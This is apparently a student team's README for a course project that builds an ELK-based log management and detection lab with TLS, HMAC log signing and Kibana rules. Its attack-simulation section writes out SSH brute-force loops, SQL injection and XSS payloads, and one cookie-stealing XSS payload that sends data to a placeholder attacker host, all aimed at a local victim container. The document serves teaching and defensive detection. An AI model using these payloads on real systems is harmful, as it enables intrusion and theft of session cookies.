# CO3069 — Centralized Log Management System
### Cryptography and Network Security · HCMUT · Semester 252

**Team**

| # | Full Name | Student ID | Role |
|---|-----------|------------|------|
| 1 | Hoàng Anh Duy | 2310458 | Infrastructure & Cryptography (ELK setup, TLS, HMAC) |
| 2 | Tô Thế Hưng | 2211384 | Data Pipeline (Logstash, Filebeat, HMAC signing) |
| 3 | Phạm Thị Hồng Hiếu | 2020025 | SOC Analyst & Pentester (Dashboard, Rules, Attacks) |

---

## Table of Contents

1. [Repository Structure](#1-repository-structure)
2. [Secrets Management](#2-secrets-management)
3. [Architecture & Design Decisions](#3-architecture--design-decisions)
4. [Phase 0 — Clean Reset](#4-phase-0--clean-reset)
5. [Phase 1 — TLS Certificate Generation](#5-phase-1--tls-certificate-generation)
6. [Phase 2 — Deploy ELK Stack](#6-phase-2--deploy-elk-stack)
7. [Phase 3 — SOC Setup](#7-phase-3--soc-setup-role-3)
8. [Phase 4 — Detection Rules](#8-phase-4--detection-rules)
9. [Phase 5 — Attack Simulation & Demo](#9-phase-5--attack-simulation--demo)
10. [Viewing Results in Kibana](#10-viewing-results-in-kibana)
11. [HMAC Log Integrity Verification](#11-hmac-log-integrity-verification)
12. [Rotating Secrets](#12-rotating-secrets)
13. [Troubleshooting](#13-troubleshooting)
14. [Security Index Reference](#14-security-index-reference)

---

## 1. Repository Structure

All commands are run from the **project root**: `~/CO3069_252_CLM/`

```
CO3069_252_CLM/                        ← PROJECT ROOT — run all commands here
└── srcs/                              ← All source code lives here
    ├── .env                           ← ⚠ Secrets (DO NOT commit)
    ├── .env.example                   ← Template for .env
    ├── docker-compose.yml             ← ELK Stack: ES + Kibana + Logstash + Filebeat
    ├── generate_test_logs.sh          ← Quick log injection script 
    ├── update_tex.py                  ← LaTeX report helper
    ├── verify_log_integrity.py        ← HMAC verification script 
    │
    ├── certs/                         ← TLS certificates (generated in Phase 1)
    │   ├── ca.crt                     ← CA public cert (trust anchor for all services)
    │   ├── ca.p12                     ← CA cert + key (PKCS12, used to sign node certs)
    │   ├── bundle.zip                 ← Intermediate zip from certutil
    │   ├── instances.yaml             ← Node list for certutil
    │   ├── elasticsearch/
    │   │   ├── elasticsearch.crt
    │   │   └── elasticsearch.key
    │   ├── kibana/
    │   │   ├── kibana.crt
    │   │   └── kibana.key
    │   └── logstash/
    │       ├── logstash.crt
    │       └── logstash.key
    │
    ├── filebeat/
    │   └── filebeat.yml               ← Inputs: auth, nginx, syslog, ufw, app logs
    │
    ├── kibana/
    │   └── kibana.yml                 ← HTTPS, RBAC encryption keys, security config
    │
    ├── logstash/
    │   ├── logstash.yml               ← Monitoring disabled, pipeline workers
    │   └── pipeline/
    │       └── main.conf              ← Grok parsing + HMAC signing + dual-index output
    │
    └── SOC/                          
        ├── generate_logs.py           ← Synthesise auth/nginx/ufw log samples
        ├── import_to_elastic.py       ← Bulk-import logs into Elasticsearch (HTTPS)
        ├── setup_kibana.py            ← Create data views, import dashboard & rules
        ├── auto_push.sh               ← Watchdog (Linux): auto-push /var/log/* to ES every 2s
        ├── auto_sync_victim.py        ← Watchdog (Windows/Docker): auto-sync logs from victim container to ES
        ├── dashboard.ndjson           ← Kibana dashboard export (4 panels)
        ├── detection_rules/
        │   └── all_rules.ndjson       ← 4 Kibana Detection Rules (JSON array)
        ├── attack_scripts/
        │   ├── attack_simulation.sh   ← Hydra + Nmap + SQLi/XSS + RBAC test
        │   └── setup_victim.sh        ← Spin up victim Docker container
        └── logs_sample/               ← Generated log files (not committed if large)
            ├── auth.log
            ├── nginx_access.log
            └── ufw.log
```

---

## 2. Secrets Management

All credentials live in `srcs/.env`. Docker Compose loads this file automatically.

| Variable | Used by | Purpose |
|----------|---------|---------|
| `ELASTIC_PASSWORD` | Elasticsearch, Logstash | Password for the `elastic` superuser |
| `KIBANA_SYSTEM_PASSWORD` | Kibana | Password for `kibana_system` built-in user |
| `LOG_HMAC_KEY` | Logstash, verify script | 256-bit key for HMAC-SHA256 log signing |
| `KIBANA_ENCRYPTION_KEY` | Kibana | Saved-object and session encryption (≥32 chars) |
| `KIBANA_REPORTING_KEY` | Kibana | Report encryption key (≥32 chars) |

**The `.env` file must never be committed.** It is already listed in `.gitignore`.

To regenerate all secrets (e.g. after a suspected compromise):

```bash
cd ~/CO3069_252_CLM/srcs
python3 -c "
import secrets, string

def alphanum(n):
    chars = string.ascii_letters + string.digits
    return ''.join(secrets.choice(chars) for _ in range(n))

print('ELASTIC_PASSWORD='       + alphanum(24))
print('KIBANA_SYSTEM_PASSWORD=' + alphanum(24))
print('LOG_HMAC_KEY='           + secrets.token_hex(32))
print('KIBANA_ENCRYPTION_KEY='  + secrets.token_hex(32))
print('KIBANA_REPORTING_KEY='   + secrets.token_hex(32))
" > .env
```

Then restart with a clean volume:

```bash
docker compose down -v && docker compose up -d
```

---

## 3. Architecture & Design Decisions

**Authentication**
- Logstash connects to Elasticsearch using `elastic` superuser (`ELASTIC_PASSWORD`).
- Kibana connects using `kibana_system` built-in user — Kibana 8.x *forbids* the `elastic` superuser for this purpose. The `kibana_system` password must be set via the Elasticsearch API after the first boot (see Phase 2).

**TLS Scope**
- Logstash → Elasticsearch: TLS 1.3, cipher `TLS_AES_256_GCM_SHA384`.
- Kibana → Elasticsearch: TLS 1.3, verified against `ca.crt`.
- Kibana UI: HTTPS on port 5601 using `kibana.crt`.
- Filebeat → Logstash: **unencrypted** (no Filebeat client certificate in this deployment).

**Log Processing (Logstash `main.conf`)**
- Full Grok parsing for SSH auth, Nginx access, and UFW firewall logs.
- HMAC-SHA256 signed on every event before indexing (payload: `timestamp|hostname|source_ip|username|message`).
- Dual-index output: all events → `logs-YYYY.MM.dd`; tagged security events → `security-alerts-YYYY.MM.dd`.

**Detection Tags Applied by Logstash**

| Tag | Trigger |
|-----|---------|
| `ssh_failed_login` | `Failed password` in auth log |
| `sql_injection` | SQLi patterns in Nginx `request_uri` |
| `xss` | XSS patterns in Nginx `request_uri` |
| `blocked_connection` | UFW `BLOCK` action |
| `access_denied` | HTTP 401 or 403 response |

---

## 4. Phase 0 — Clean Reset

Run this to tear down everything and start from scratch.

```bash
cd ~/CO3069_252_CLM/srcs

# Stop containers and delete the named volume (es_data)
docker compose down -v --remove-orphans

# Delete generated certificates (keeps instances.yaml)
sudo rm -rf certs/elasticsearch certs/kibana certs/logstash
sudo rm -f  certs/ca.crt certs/ca.p12 certs/bundle.zip

# Optional: regenerate secrets
# (run the python3 command from Section 2 above)
```

Continue from Phase 1.

---

## 5. Phase 1 — TLS Certificate Generation

> **Must be done before the first `docker compose up`.**

### Step 0 — Prepare the certs directory

```bash
cd ~/CO3069_252_CLM/srcs
chmod 777 ./certs
```

> **Why:** On Docker Desktop (macOS/Windows), the certutil process runs as UID 1000 inside the container, which differs from your host UID. `chmod 777` lets both UIDs write to the directory.

### Step 1 — Generate the CA (PKCS12)

```bash
docker run --rm \
  -v "$(pwd)/certs:/certs" \
  docker.elastic.co/elasticsearch/elasticsearch:8.12.0 \
  bin/elasticsearch-certutil ca --out /certs/ca.p12 --pass ""
```

### Step 2 — Export the CA public certificate (PEM)

This extracts `ca.crt`, which all services mount as their TLS trust anchor. Skipping this step causes Elasticsearch to fail with `ca.crt does not exist`.

```bash
docker run --rm \
  -v "$(pwd)/certs:/certs" \
  docker.elastic.co/elasticsearch/elasticsearch:8.12.0 \
  bash -c "openssl pkcs12 -in /certs/ca.p12 -nokeys -out /certs/ca.crt -passin pass:"
```

### Step 3 — Generate node certificates

Create `certs/instances.yaml`:

```yaml
instances:
  - name: elasticsearch
    dns: [elasticsearch]
  - name: logstash
    dns: [logstash]
  - name: kibana
    dns: [kibana]
```

Then generate and unzip:

```bash
docker run --rm \
  -v "$(pwd)/certs:/certs" \
  docker.elastic.co/elasticsearch/elasticsearch:8.12.0 \
  bin/elasticsearch-certutil cert \
    --ca /certs/ca.p12 --ca-pass "" \
    --pem \
    --in /certs/instances.yaml \
    --out /certs/bundle.zip --silent

unzip certs/bundle.zip -d certs/
```

### Step 4 — Restore ownership and permissions

```bash
sudo chown -R $(id -u):$(id -g) ./certs
chmod 755 ./certs
```

The unzipped output places certs in `certs/elasticsearch/`, `certs/logstash/`, `certs/kibana/` — matching the Docker volume mounts.

---

## 6. Phase 2 — Deploy ELK Stack

### Step 1 — Set vm.max_map_count (Linux / WSL — required for Elasticsearch)

```bash
sudo sysctl -w vm.max_map_count=262144
# Make it permanent:
echo "vm.max_map_count=262144" | sudo tee -a /etc/sysctl.conf
```

### Step 2 — Start Elasticsearch first, then set kibana_system password

```bash
cd ~/CO3069_252_CLM/srcs

# Load password from .env
source <(grep -E '^(ELASTIC|KIBANA_SYSTEM)_PASSWORD' .env)

docker compose up -d elasticsearch
# Wait ~60 s for the healthcheck to pass, then:
docker exec elasticsearch curl -sk \
  -u "elastic:${ELASTIC_PASSWORD}" \
  -X POST "https://localhost:9200/_security/user/kibana_system/_password" \
  -H "Content-Type: application/json" \
  -d "{\"password\":\"${KIBANA_SYSTEM_PASSWORD}\"}"
# Expected response: {}
```

### Step 3 — Start all remaining services

```bash
docker compose up -d
```

### Step 4 — Verify

```bash
docker compose ps
# All four containers must be Up (healthy)

# Test Elasticsearch
curl -k -u elastic:${ELASTIC_PASSWORD} \
  https://localhost:9200/_cluster/health?pretty
# Expected: "status": "yellow" or "green"

# Test Kibana
curl -k https://localhost:5601/api/status 2>/dev/null \
  | python3 -m json.tool | grep '"level"'
# Expected: "level": "available"
```

**Open Kibana:** `https://localhost:5601`
- Accept the self-signed certificate warning (Advanced → Proceed).
- Login: `elastic` / value of `ELASTIC_PASSWORD` in `.env`

---

## 7. Phase 3 — SOC Setup (Role 3)

> **Windows (PowerShell):** Run all commands from project root `E:\Download\Assignment10`

### Step 0 — Export environment variable (PowerShell)

```powershell
$EPASS = (Get-Content srcs\.env | Where-Object { $_ -match '^ELASTIC_PASSWORD=' }) -replace 'ELASTIC_PASSWORD=',''
$HMAC  = (Get-Content srcs\.env | Where-Object { $_ -match '^LOG_HMAC_KEY=' })      -replace 'LOG_HMAC_KEY=',''
Write-Host "EPASS = $EPASS"
Write-Host "HMAC  = $HMAC"
```

### Step 1 — Generate synthetic log data (log mau)

```powershell
python srcs/SOC/generate_logs.py --lines 2000 --output-dir srcs/SOC/logs_sample
```

Expected output:
```
[+] auth.log          → srcs/SOC/logs_sample/auth.log  (1456 lines)
[+] nginx_access.log  → srcs/SOC/logs_sample/nginx_access.log  (923 lines)
[+] ufw.log           → srcs/SOC/logs_sample/ufw.log  (400 lines)
```

### Step 2 — Import logs into Elasticsearch

```powershell
python srcs/SOC/import_to_elastic.py --password changeme_elastic_password
```

Expected output:
```
[*] Skip SSL verify (cert tu ky — binh thuong voi stack nay)
[+] Ket noi thanh cong: https://localhost:9200 (ES 8.12.0)
[*] Auth: 1456 docs parsed (128 security alerts)
    → logs-2026.05.12: 1456 OK
    → security-alerts-2026.05.12: 128 OK
[*] Nginx: 923 docs parsed (258 security alerts)
[*] UFW: 400 docs parsed (400 security alerts)
```

> **Luu y:** `import_to_elastic.py` dua log truc tiep len Elasticsearch qua API (bo qua
> Filebeat → Logstash). Day la cach nhanh nhat de co du lieu demo tren Windows.
> Pipeline Filebeat → Logstash → ES hoat dong chinh xac khi co may ao Linux lam Victim.

### Step 3 — Import dashboard and detection rules

```powershell
python srcs/SOC/setup_kibana.py --password changeme_elastic_password
```

Expected output:
```
[*] Waiting for Kibana ... OK (available)
[*] Creating Data Views...
  [+] All Logs (logs-*)
  [+] Security Alerts (security-alerts-*)
[*] Importing Dashboard from srcs/SOC/dashboard.ndjson...
  [+] Dashboard imported successfully!
[*] Importing 4 Detection Rules...
  [+] [Role3] SSH Brute-force Detection
  [+] [Role3] Port Scan / Path Enumeration Detection
  [+] [Role3] Web Attack — SQL Injection & XSS
  [+] [Role3] Privilege Escalation — Sudo/Su Detection
[+] Done!
```

---

## 8. Phase 4 — Detection Rules

### Fix: Security menu or Alerts tab is missing

This is the most common issue. The Kibana Security Detection Engine must be **initialised once** before use.

**Step 1 — Initialise the Security Engine**

```bash
curl -k -X POST \
  -u elastic:$EPASS \
  -H 'kbn-xsrf: true' \
  'https://localhost:5601/api/detection_engine/index'
# Required response: {"acknowledged":true}
```

**Step 2 — Navigate to Security**

```
Menu ☰ → Security → Alerts
```

If the Security item is missing from the left sidebar:
- Make sure you are logged in as `elastic` (not `viewer_user`)
- Navigate directly: `https://localhost:5601/app/security/alerts`
- Try a hard refresh: `Ctrl + Shift + R`

**Step 3 — Enable the 4 rules**

```
Security → Rules → Detection rules (SIEM)
→ Click each rule → toggle Enabled (blue)
```

**Step 4 — Fix empty Alerts tab**

| Cause | Fix |
|-------|-----|
| Time range too narrow | Change to **Last 24 hours** (top-right clock icon) |
| Rules not yet enabled | Enable all 4 rules (Step 3 above) |
| Rules haven't run yet | Wait 1–2 minutes after enabling |
| `security-alerts-*` index empty | Re-run Step 2 of Phase 3 |
| Data views missing | `python3 srcs/SOC/setup_kibana.py --password $EPASS --skip-rules` |

**Distinguish the two alert stores:**

| Index | Created by | Visible in |
|-------|-----------|-----------|
| `security-alerts-*` | `import_to_elastic.py` | Kibana → Discover |
| `.alerts-security.alerts-default` | Kibana Detection Rules | Kibana → Security → Alerts |

```bash
# Check both counts
kcurl 'https://localhost:9200/security-alerts-*/_count?pretty'
kcurl 'https://localhost:9200/.alerts-security.alerts-default/_count?pretty'
```

### Detection Rules Summary

| Rule | Type | Severity | Threshold | Window | MITRE |
|------|------|----------|-----------|--------|-------|
| SSH Brute-force | threshold | High | ≥ 5 failures / same IP | 60 s | T1110 |
| Port Scan | threshold | Medium | ≥ 20 requests / same IP | 10 s | T1046 |
| Web Attack (SQLi & XSS) | query | Critical | tag match | 5 min | T1190 |
| Privilege Escalation | query | Critical | tag match | 5 min | T1548.003 |

---

## 9. Phase 5 — Attack Simulation & Demo

### Before you start — prepare two windows

| Window | Purpose |
|--------|---------|
| **Terminal** | Run attack commands |
| **Browser** | Kibana with 4 tabs open (Dashboard / Alerts / Discover / Rules) |

On every Kibana tab: set **auto-refresh to 5 seconds** (clock icon, top right) and **time range to Last 24 hours**.

### Step 1 — Create the victim container

```bash
bash srcs/SOC/attack_scripts/setup_victim.sh
```

Expected result:
```
════════════════════════════════════
  Victim Container Ready
════════════════════════════════════
  SSH : localhost:2222  (root/rootpass · testuser/password123)
  Web : http://localhost:8081
```

Verify:
```bash
curl -s http://localhost:8081 | grep "Test Web"
sudo apt install -y hydra nmap sshpass
```

### Step 2 — Option A: `auto_sync_victim.py` (Windows/Docker recommended)

The watchdog connects into the `victim` container every 2 seconds, extracts the logs, pushes new data to Elasticsearch, and clears the internal logs.

**Terminal 1 — start watchdog (PowerShell):**
```powershell
python srcs/SOC/auto_sync_victim.py changeme_elastic_password
```

**Terminal 2 — generate attack traffic:**
```powershell
# Option A: use Live Attack simulator script
python srcs/SOC/live_attack.py changeme_elastic_password
```

When the watchdog detects data:
```
🚨 Phát hiện SSH Attack / Leo quyền! Đang tự động đẩy lên Kibana...
[+] Kết nối thành công: https://localhost:9200 (ES 8.12.0)
[*] Auth: 1 docs parsed (1 security alerts)
```

Watch the Kibana **Alerts** tab update in real time.

### Step 3 — Option B: `attack_simulation.sh` (Linux / WSL)

```bash
# Dry run — print commands without executing
bash srcs/SOC/attack_scripts/attack_simulation.sh

# Live run
VICTIM=localhost SSH_PORT=2222 WEBPORT=8081 \
  bash srcs/SOC/attack_scripts/attack_simulation.sh --run
```

### Attack Reference (Manual Testing on Windows)

#### Attack 1 — SSH Brute-force & Privilege Escalation

```powershell
# SSH Brute force (Fail password 6 times)
1..6 | ForEach-Object { sshpass -p "wrong" ssh -o StrictHostKeyChecking=no root@localhost -p 2222 2>$null }

# Privilege Escalation (Login as testuser and try su)
ssh testuser@localhost -p 2222
> su root
> [Enter wrong password]
```

**Kibana → Alerts:** `[Role3] SSH Brute-force Detection` or `Privilege Escalation Attempt`  
**Kibana → Discover:** `tags: "ssh_failed_login"` or `tags: "privilege_escalation"`

#### Attack 2 — Port Scan (Nmap Signature)

```powershell
# Simulate Nmap scanner footprint
1..10 | ForEach-Object { curl.exe -A "Nmap Scripting Engine 7.93" http://localhost:8081/ }
```

**Kibana → Alerts:** `[Role3] Port Scan` — **Medium**  
**Kibana → Discover:** `tags: "potential_port_scan"`

#### Attack 3 — SQL Injection (curl)

```powershell
curl.exe "http://localhost:8081/products.php?id=1%27%20UNION%20SELECT%20null,username,password%20FROM%20users--"
curl.exe "http://localhost:8081/search?q=<script>alert(1)</script>"
```

**Kibana → Alerts:** `[Role3] Web Attack` — **Critical**  
**Kibana → Discover:** `tags: "sql_injection"` or `tags: "xss"`

#### Attack 4 — XSS (curl)

```bash
XSS=(
  "<script>alert(document.cookie)</script>"
  "<img src=x onerror=alert(1)>"
  "<svg onload=fetch('https://evil.example.com/'+document.cookie)>"
)

for p in "${XSS[@]}"; do
  enc=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))")
  curl -sS --max-time 3 \
    "http://localhost:8080/search?q=${enc}" \
    -o /dev/null -w "XSS → HTTP %{http_code}\n" || true
done
```

**Kibana → Dashboard:** "web attack type" panel updates with XSS slice.

#### Attack 5 — RBAC Test (403 Forbidden)

```bash
# Create a viewer user (once)
curl -k -X PUT \
  -u elastic:$EPASS \
  -H 'Content-Type: application/json' \
  'https://localhost:9200/_security/user/viewer_user' \
  -d '{"password":"viewerpass123","roles":["kibana_viewer"],
       "full_name":"Viewer Demo"}'
# Expected: {"created":true}

# Attempt DELETE as viewer → must receive 403
TODAY=$(date +%Y.%m.%d)
curl -k -v -X DELETE \
  -u viewer_user:viewerpass123 \
  "https://localhost:9200/logs-${TODAY}/_doc/1" 2>&1 | grep '< HTTP'
# Expected: < HTTP/1.1 403 Forbidden
```

---

## 10. Viewing Results in Kibana

### Kibana URL Reference

| Page | URL |
|------|-----|
| Dashboard | `https://localhost:5601/app/dashboards` |
| Security Alerts | `https://localhost:5601/app/security/alerts` |
| Detection Rules | `https://localhost:5601/app/security/rules` |
| Discover | `https://localhost:5601/app/discover` |
| Stack Management | `https://localhost:5601/app/management` |

### Dashboard Panels

Open **[Role3] Security Monitoring Dashboard** and verify all 4 panels show data:

| Panel | Type | Data View | KQL Filter |
|-------|------|-----------|------------|
| SSH Login Failures Over Time | Bar chart | `logs-*` | `tags: ssh_failed_login` |
| Top Attacker IPs | Data table | `security-alerts-*` | — |
| Web Attack Types (SQLi/XSS) | Donut chart | `security-alerts-*` | `tags: sql_injection OR xss` |
| Total Security Alerts | Metric card | `security-alerts-*` | — |

If any panel is empty: click **Edit** → verify the data view is set correctly for that panel.

### Discover Filters by Attack Type

| What to see | Data View | KQL |
|------------|-----------|-----|
| SSH brute-force | All Logs | `tags: "ssh_failed_login"` |
| SQL injection | All Logs | `tags: "sql_injection"` |
| XSS | All Logs | `tags: "xss"` |
| Port scan | All Logs | `tags: "potential_port_scan"` |
| Privilege escalation | All Logs | `tags: "privilege_escalation"` |
| All security events | Security Alerts | *(no filter needed)* |

### Quick Terminal Checks

```bash
# All indices and document counts
kcurl 'https://localhost:9200/_cat/indices?v&h=index,docs.count'

# Count security alerts (custom import)
kcurl 'https://localhost:9200/security-alerts-*/_count?pretty'

# Count Kibana Detection Engine alerts
kcurl 'https://localhost:9200/.alerts-security.alerts-default/_count?pretty'

# Count SSH brute-force events
kcurl 'https://localhost:9200/logs-*/_search?pretty' \
  -H 'Content-Type: application/json' \
  -d '{"query":{"term":{"tags":"ssh_failed_login"}},"track_total_hits":true}' \
  | python3 -m json.tool | grep '"value"'
```

---

## 11. HMAC Log Integrity Verification

Every log event is signed with HMAC-SHA256 by the Logstash Ruby filter before indexing.

**Payload format:** `@timestamp | host.name | source.ip | user.name | message`

### Demo all-in-one (Windows PowerShell) — Recommended

Script `demo_hmac.py` performs all 4 steps automatically:
1. Creates a log event and signs it with HMAC-SHA256
2. Verifies integrity **before** tampering → `INTEGRITY OK ✅`
3. Simulates attacker modifying `message` field in Elasticsearch
4. Verifies integrity **after** tampering → `INTEGRITY FAIL ❌`

```powershell
python srcs/SOC/demo_hmac.py changeme_elastic_password
```

Expected output:
```
[Buoc 2] Xac minh tinh toan ven TRUOC khi bi gia mao
  Stored HMAC   : 7e0589e9d4692ada4bd71e28e50d42a653afca31f0e3d685ef28c077421c1d92
  Expected HMAC : 7e0589e9d4692ada4bd71e28e50d42a653afca31f0e3d685ef28c077421c1d92
  Match?        : True
  >>> KET QUA: INTEGRITY OK - Log chua bi gia mao! [PASS]

[Buoc 3] Ke tan cong sua noi dung log trong Elasticsearch...
  Truoc: "Failed password for root from 185.220.101.34 port 45678 ssh2"
  Sau  : "** LOG BI XOA BOI HACKER - Bang chung da bi tieu huy **"

[Buoc 4] Xac minh tinh toan ven SAU khi bi gia mao
  Stored HMAC   : 7e0589e9d4692ada4bd71e28e50d42a653afca31f0e3d685ef28c077421c1d92
  Expected HMAC : 0a2804e8310b1aa1817266f540d8c49fa8fc751bb163aecb9d6c17cb459324a5
  Match?        : False
  >>> KET QUA: INTEGRITY FAIL - PHAT HIEN LOG BI TAMPER! [DETECTED]
```

### Filebeat Resilience Test (Khong mat log khi Filebeat tat)

Demo `demo_filebeat_resilience.py` simulates the scenario where the log agent crashes and verifies that no logs are lost when it restarts.

```powershell
python srcs/SOC/demo_filebeat_resilience.py changeme_elastic_password
```

Alternatively, demonstrate manually in 3 terminals:

**Terminal 1 (Robot — simulate Filebeat):**
```powershell
# Start then STOP to simulate crash
python srcs/SOC/auto_sync_victim.py changeme_elastic_password
# Press Ctrl+C to stop
```

**Terminal 2 (attack while agent is stopped):**
```powershell
# Generate logs that accumulate in victim, not yet shipped
curl.exe "http://localhost:8081/products.php?id=1%27%20UNION%20SELECT--"
# Confirm logs are stuck in victim:
docker exec victim cat /var/log/nginx/access.log
```

**Terminal 1 again (restart agent):**
```powershell
# Restart Robot — it picks up all backlogged logs
python srcs/SOC/auto_sync_victim.py changeme_elastic_password
# Expected: immediately prints "Phat hien Web Attack!"
```

---

## 12. Rotating Secrets

### Full rotation (data loss — rebuilds from scratch)

```bash
cd ~/CO3069_252_CLM/srcs
docker compose down -v
# regenerate .env (see Section 2)
docker compose up -d
```

### Rotate only ELASTIC_PASSWORD (no data loss)

```bash
source <(grep '^ELASTIC_PASSWORD' srcs/.env | sed 's/^/OLD_/')
# edit srcs/.env → set new ELASTIC_PASSWORD

curl -k -u "elastic:${OLD_ELASTIC_PASSWORD}" \
  -X POST "https://localhost:9200/_security/user/elastic/_password" \
  -H "Content-Type: application/json" \
  -d "{\"password\":\"${ELASTIC_PASSWORD}\"}"

docker compose restart logstash
```

### Rotate only KIBANA_SYSTEM_PASSWORD (no data loss)

```bash
source <(grep '^ELASTIC_PASSWORD\|^KIBANA_SYSTEM_PASSWORD' srcs/.env)
curl -k -u "elastic:${ELASTIC_PASSWORD}" \
  -X POST "https://localhost:9200/_security/user/kibana_system/_password" \
  -H "Content-Type: application/json" \
  -d "{\"password\":\"${KIBANA_SYSTEM_PASSWORD}\"}"

docker compose restart kibana
```

---

## 13. Troubleshooting

### Issue 1 — Kibana fatal: `definition for this key is missing`

**Symptom:**
```
FATAL  Error: [config validation of [xpack.actions].enabled]: definition for this key is missing
```
**Cause:** Kibana 8.x rejects any unrecognised config key as a fatal error.

**Fix:** These keys were removed from `kibana/kibana.yml`:

| Removed key | Reason |
|-------------|--------|
| `xpack.actions.enabled` | Always enabled in 8.x |
| `xpack.alerting.enabled` | Always enabled in 8.x |
| `xpack.canvas.enabled` | Removed in 8.11+ |
| `xpack.security.sessionTimeout` | Replaced by `session.idleTimeout` and `.lifespan` |
| `xpack.ml.enabled` | No toggle needed on basic license |
| `monitoring.ui.enabled` | Moved to `xpack.monitoring.*` |
| `xpack.infra.enabled`, `xpack.apm.enabled` | Not valid standalone toggles in 8.12 |

---

### Issue 2 — Logstash: `Connection refused` to `http://elasticsearch:9200`

**Cause:** Logstash's built-in X-Pack monitor connects via plain HTTP, but Elasticsearch only accepts HTTPS. This is separate from the pipeline output.

**Fix:** `logstash/logstash.yml` disables monitoring entirely:
```yaml
xpack.monitoring.enabled: false
monitoring.enabled: false
```

---

### Issue 3 — Logstash/Kibana start before Elasticsearch is ready

**Cause:** `depends_on` only waits for the container to start, not for Elasticsearch to finish bootstrapping (30–60 s).

**Fix:** `docker-compose.yml` uses a healthcheck on Elasticsearch and `condition: service_healthy` on Logstash/Kibana:
```yaml
healthcheck:
  test: ["CMD-SHELL", "curl -sk https://localhost:9200 -o /dev/null && echo ok"]
  interval: 15s
  timeout: 10s
  retries: 12
  start_period: 60s
```

---

### Issue 4 — Elasticsearch warns: `received plaintext http traffic on an https channel`

**Cause:** Deprecated Logstash output plugin parameters (`ssl => true`, `cacert =>`) are silently ignored in Logstash 8.x, causing it to fall back to HTTP.

**Fix:** `logstash/pipeline/main.conf` uses the current parameter names:

| Old (ignored) | New (Logstash 8.x) |
|--------------|-------------------|
| `ssl => true` | `ssl_enabled => true` |
| `cacert => "..."` | `ssl_certificate_authorities => ["..."]` |

```bash
docker compose restart logstash
```

---

### Issue 5 — Elasticsearch fatal: `ca.crt does not exist`

**Cause:** `elasticsearch-certutil ca` only produces `ca.p12` (PKCS12). The PEM `ca.crt` must be extracted separately.

**Fix:** Run Step 2 of Phase 1 to extract `ca.crt` from `ca.p12`.

---

### Issue 5b — `AccessDeniedException` during certificate generation

**Cause:** On macOS/Windows, Docker containers run as UID 1000 which cannot write to a directory owned by your host user.

**Fix:**
```bash
sudo chown -R $(id -u):$(id -g) ./certs
chmod 777 ./certs
# Run certutil command (no --user flag)
chmod 755 ./certs  # restore after generation
```

---

### Issue 6 — Kibana fatal: `elastic` superuser is forbidden

**Cause:** Kibana 8.x forbids using `elastic` as `elasticsearch.username`.

**Fix:** Use `kibana_system` and set its password via the API (Phase 2, Step 2).

---

### Issue 7 — Filebeat: `No files matching /var/log/nginx/access.log`

**Cause:** Filebeat polls for files that don't exist yet. This is harmless — it will start collecting once the file appears. No action needed.

---

### Issue 8 — `import_to_elastic.py`: 0 docs parsed

**Cause:** Log files are empty or the default paths don't match your layout.

**Fix:**
```bash
ls -la srcs/SOC/logs_sample/
# If empty, regenerate:
python3 srcs/SOC/generate_logs.py --lines 2000
```

---

### Issue 9 — `auto_push.sh`: ELASTIC_PASSWORD is empty

**Cause:** Script reads `../.env` relative to its location. Must be run from `srcs/SOC/`.

**Fix:**
```bash
cd ~/CO3069_252_CLM/srcs/SOC
bash auto_push.sh
```

---

### Issue 10 — `vm.max_map_count` too low (Elasticsearch won't start)

```bash
sudo sysctl -w vm.max_map_count=262144
docker compose restart elasticsearch
```

---

## 14. Security Index Reference

| Index pattern | Contents | Created by |
|---------------|----------|-----------|
| `logs-YYYY.MM.dd` | All ingested log events (normal + security) | Logstash / `import_to_elastic.py` |
| `security-alerts-YYYY.MM.dd` | Events tagged `security_alert` | Logstash / `import_to_elastic.py` |
| `.alerts-security.alerts-default` | Alerts generated by Kibana Detection Rules | Kibana Detection Engine |
| `.kibana*` | Kibana saved objects (dashboards, data views) | Kibana |

### Quick Command Reference

```bash
# ── Environment setup (once per terminal) ──────────────────────────────────
cd ~/CO3069_252_CLM
export EPASS=$(grep '^ELASTIC_PASSWORD=' srcs/.env | cut -d= -f2 | tr -d $'\r\n ')
export HMAC=$(grep '^LOG_HMAC_KEY='      srcs/.env | cut -d= -f2 | tr -d $'\r\n ')
alias kcurl='curl -k -u elastic:$EPASS'

# ── Stack management ────────────────────────────────────────────────────────
cd srcs && docker compose up -d          # Start
cd srcs && docker compose down           # Stop (keep data)
cd srcs && docker compose down -v        # Stop + delete all data
cd srcs && docker compose ps             # Status
cd srcs && docker compose logs -f kibana # Live logs

# ── Phase 3 (SOC setup) ─────────────────────────────────────────────────────
python3 srcs/SOC/generate_logs.py --lines 2000
python3 srcs/SOC/import_to_elastic.py --password $EPASS
python3 srcs/SOC/setup_kibana.py --password $EPASS

# ── Security Engine init (required once) ────────────────────────────────────
curl -k -X POST -u elastic:$EPASS -H 'kbn-xsrf: true' \
  https://localhost:5601/api/detection_engine/index

# ── Phase 5 (attack demo) ───────────────────────────────────────────────────
bash srcs/SOC/attack_scripts/setup_victim.sh       # Create victim
cd srcs/SOC && bash auto_push.sh                   # Terminal 1: watchdog
sudo bash srcs/generate_test_logs.sh               # Terminal 2: inject logs

# ── HMAC demo ───────────────────────────────────────────────────────────────
TODAY=$(date +%Y.%m.%d)
ID=$(kcurl "https://localhost:9200/logs-${TODAY}/_search?size=1" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['hits']['hits'][0]['_id'])")
python3 srcs/verify_log_integrity.py "logs-${TODAY}" "$ID" "$HMAC" "$EPASS"
kcurl -X POST -H 'Content-Type: application/json' \
  "https://localhost:9200/logs-${TODAY}/_update/$ID" \
  -d '{"doc":{"message":"TAMPERED"}}'
python3 srcs/verify_log_integrity.py "logs-${TODAY}" "$ID" "$HMAC" "$EPASS"

# ── Reset data only (keep containers) ───────────────────────────────────────
TODAY=$(date +%Y.%m.%d)
kcurl -X DELETE "https://localhost:9200/logs-${TODAY}"
kcurl -X DELETE "https://localhost:9200/security-alerts-${TODAY}"
docker rm -f victim
```